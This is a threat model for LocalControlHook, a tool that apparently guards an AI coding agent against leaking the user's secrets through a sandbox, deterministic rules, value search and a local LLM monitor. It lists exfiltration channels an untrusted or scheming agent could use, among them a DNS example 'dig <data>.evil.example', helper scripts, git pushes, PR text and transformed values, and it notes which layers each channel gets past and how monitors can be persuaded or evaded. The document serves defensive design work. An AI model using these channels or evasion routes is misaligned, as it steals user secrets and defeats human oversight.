# Threat Model

This document says what `LocalControlHook` is meant to protect, from whom, and which layer is responsible for each leak channel. It describes the target design. The [last section](#what-v01-does-today) lists what v0.1 actually does, which is much less.

## Asset

The **values** of the user's secrets: `.env` entries, SSH and cloud keys, API tokens. It does not matter whether the value sits in a file, in an environment variable, or already in the agent's context.

A leak is any transfer of such a value to a party the user did not choose for it. Encoded, split, or otherwise recoverable copies count.

Not covered: confidentiality of source code or personal data in general, and integrity (for example destructive commands or backdoors in code).

## Adversary

The agent is untrusted for any reason: a prompt injection it read, or its own scheming. We do not distinguish the two, because the hook sees the same tool call in both cases.

The agent can:

- choose every tool call, its order, and its timing, including parallel calls;
- write all of `tool_args`, including shell comments and the Bash `description` field, so any text there may be an attempt to persuade the monitor;
- create files and scripts, then run them;
- read a secret in one step and use it many steps later, in any encoding;
- know that the monitor exists and how it works;
- see why a call was blocked (on exit code 2 the hook's stderr goes back to the agent), and try again with a different call.

The agent cannot, by assumption, change the user's prompt, the hook, its settings, its state, or the model weights. This assumption has to be enforced, not just stated: the hook's files and state must be outside the paths the agent can write.

## Trusted components

| Component | What we rely on |
|---|---|
| User | Gives honest tasks and configures the allowlists |
| OS kernel | Enforces file and process isolation |
| Sandbox | Enforces the profile below |
| Claude Code | Calls the hook before each matched tool call and honours exit code 2 |
| Hook code, settings, state | Not modified by the agent |
| Ollama and model weights | Run locally and do not work for the attacker |

"Trusted" for the monitor model means it does not collude with the agent. It does **not** mean its verdicts are reliable: its input is written by the adversary.

### Required sandbox profile

The table below assumes the Claude Code sandbox with these [settings](https://code.claude.com/docs/en/settings-reference#sandbox-settings). The default configuration does not meet this profile:

- `sandbox.enabled: true` and `sandbox.failIfUnavailable: true`;
- `sandbox.network.strictAllowlist: true`, so unknown hosts are denied instead of depending on the permission mode;
- `sandbox.allowUnsandboxedCommands: false` and no `excludedCommands`;
- `sandbox.credentials` entries for every secret file and variable, including the project's own `.env`. Mode `deny` hides the value. Mode `mask` gives commands a placeholder, but on macOS a masked file is simply unreadable.

**This assumption is weaker than it looks.** The [documentation](https://code.claude.com/docs/en/sandboxing) says Bash sandboxing "isn't a security boundary" and that anyone who can choose the commands Claude runs can get around it. Our adversary is exactly that. The profile above closes the example the documentation gives (rerunning a command outside the sandbox), but we have not shown that it closes every route. For a stronger guarantee, run the whole Claude Code process in a [container, VM, or the sandbox runtime](https://code.claude.com/docs/en/sandbox-environments).

## Out of scope

- Kernel exploits and sandbox escapes.
- A malicious user.
- The agent's own model provider. Whatever the agent reads is sent to that provider. A local monitor does not send the secret to *another* party, but it does not keep the secret on the machine either.
- Covert channels that carry no recognizable value in the arguments: timing, message order, or the choice between harmless-looking actions.

## Leak channels and responsible layers

- **Sandbox**: the profile above. It covers commands started by Bash and their child processes. `Read`, `Edit`, `Write`, `WebFetch`, hooks, and local MCP servers [run outside it](https://code.claude.com/docs/en/sandbox-reference#what-runs-outside-the-sandbox).
- **Rules**: deterministic checks on the tool name, destination, and paths in `tool_args`.
- **Value search**: a deterministic comparison of outgoing content with the known secret values and their common encodings.
- **Model**: the local LLM monitor.

"Yes" means the layer can stop the channel, "partly" means only some forms of it, "no" means it cannot see or control it. The **responsible layer** must stop the channel on its own. If it lets the leak through, that is a bug in that layer, even if another layer happens to catch it.

| # | Channel | Sandbox | Rules | Value search | Model | Responsible layer |
|---|---|---|---|---|---|---|
| 1 | Unknown host, from the shell | Yes: host not in allowlist | Partly: only hosts written in the command | Partly: only if the value is in the arguments | Partly | **Sandbox** |
| 2 | Unknown host, through `WebFetch` | No: runs outside | Yes: allowlist on the URL host | Partly: only a known encoding | Partly | **Rules** |
| 3 | DNS, e.g. `dig <data>.evil.example` | Yes: no direct network access [a] | Partly: known tools only | Partly: labels split the value | Partly | **Sandbox** |
| 4 | Push to the user's own repository | No: the host is allowed | No: the destination is legitimate | Yes, if it scans the outgoing commits [b] | Partly: sees the command, not the commits | **Value search** |
| 5 | Text of a PR or issue | No: the host is allowed | No: the destination is legitimate | Yes, including text passed as a file [b] | Partly | **Value search** |
| 6 | Package publishing | No, if the registry is allowed for installs | Yes: block unless the user asked to publish | Partly: must open the package [b] | Partly | **Rules** |
| 7 | Secret written to a repository file | No: the working directory is writable | Partly: by path only | Yes: the value is in the content | Partly | **Value search** |
| 8 | Intermediary script, e.g. `python3 send.py` | Yes: the script inherits the credential and host limits | No: sees only the script name | Partly: only a value written into the script | Partly | **Sandbox** |
| 9 | MCP: server or tool the user did not approve | No: runs outside | Yes: allowlist of servers and tools | Partly | Partly | **Rules** |
| 10 | MCP: approved server, secret in the arguments | No: runs outside | No: the destination is legitimate | Yes: the value is in the arguments | Partly | **Value search** |
| 11 | Channels 4, 5, 7, 10 with a value transformed beyond the known encodings | No | No | No | Partly: only if the transformation or a mismatch with the user's task is visible | **Model**, without a guarantee |

[a] Derived from the documentation, which says that direct connections are blocked and shows a direct request failing with `Could not resolve host`. It does not discuss DNS tunnelling, and we have not tested it. A wildcard such as `*.example.com` in the allowlist may reopen this channel.

[b] The value is not in `tool_args`: `git push origin main`, `gh pr create --body-file notes.md`, and `npm publish` do not show what they send. A search over the arguments alone misses channels 4 and 6 completely and channel 5 when the text is in a file.

### What follows from the table

- The model is responsible only for row 11. That is the case behind the project's [research question](../README.md#research-question). Any benefit in the other rows should be credited to a deterministic layer first.
- Row 11 is where the agent has the most freedom, so a missed leak there is expected and has to be measured. If the agent transforms the value in its context and sends only an innocent-looking result, no layer sees it.
- A script that reads a secret missing from the credential list and sends it to an allowed host passes every layer. The credential list is therefore part of the security configuration.

## What v0.1 does today

| Layer | State in v0.1 |
|---|---|
| Sandbox | Not configured or checked by this project |
| Rules | A session taint flag and a substring list of network tools. They decide when to call the model; they block nothing themselves. The allowlist in [`baselines.py`](../baselines.py) is used only for evaluation |
| Value search | Not implemented |
| Model | Called when the session is tainted or a network tool is detected |

So in v0.1 no responsible layer except the model is in place, and the model showed no benefit over simple rules in the pilot. `Write`, `Edit`, and `Grep` do not reach the hook at all. See [Known Limitations](../README.md#known-limitations).
